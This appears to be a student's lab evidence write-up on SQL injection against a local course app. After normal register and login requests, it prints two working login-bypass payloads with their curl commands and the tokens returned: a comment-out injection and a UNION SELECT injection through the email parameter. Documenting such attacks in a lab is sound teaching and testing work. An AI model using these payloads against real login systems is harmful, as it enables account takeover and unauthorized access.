# Lab 6 - SQL injection: evidence (Task 6-A)

## Setup

```bash
rm -f grouppay.db
.venv/bin/uvicorn app.main:app --port 8006
curl -s localhost:8006/health                    
```

## Normal behaviour

| # | Request | Status | Body |
|---|---------|--------|------|
| 1 | register alice | 200 | `{"email":"alice@x.com"}` |
| 2 | login, correct password | 200 | token for `alice` |
| 3 | login, wrong password | 401 | `bad password` |
| 6 | login, unknown email, no injection | 404 | `user not found` |

```bash
BASE=localhost:8006/api
curl -X POST "$BASE/register?email=alice%40x.com&password=secret123"
curl -X POST "$BASE/login?email=alice%40x.com&password=secret123"
curl -X POST "$BASE/login?email=alice%40x.com&password=wrongpass"
curl -X POST "$BASE/login?email=nobody%40x.com&password=x"
```

### as exprected

```shell
mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/register?email=alice%40x.com&password=secret123"
{"email":"alice@x.com"}

mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=alice%40x.com&password=secret123" 
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"}

mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=alice%40x.com&password=wrongpass" 
{"detail":"bad password"}

mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=nobody%40x.com&password=x"          
{"detail":"user not found"}mori@pc-moritz:~/git/group-pay> 
```


## Exploit A - comment-out auth bypass

```bash
mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=alice%40x.com'--&password=anything"
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"}
```

**Result:** 200, and the token without putting in the password. This is the result of the password check being commented out by the '--' in the sql statement

## Exploit B - UNION bypass (not a body dump)

```bash
mori@pc-moritz:~/git/group-pay> curl -X POST "$BASE/login?email=x'%20UNION%20SELECT%20id,password_hash%20FROM%20users--&password=x"
{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"}
```

**Result:** 200, and the token of the only entry in users. The password check also is skippd and the email variable is used to inject a union

## Token returned by all three (identical)

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjF9.poptiU4cVJayalWC_n2zGrb1_6Rnzd48TbWLbpsu7lM"
```
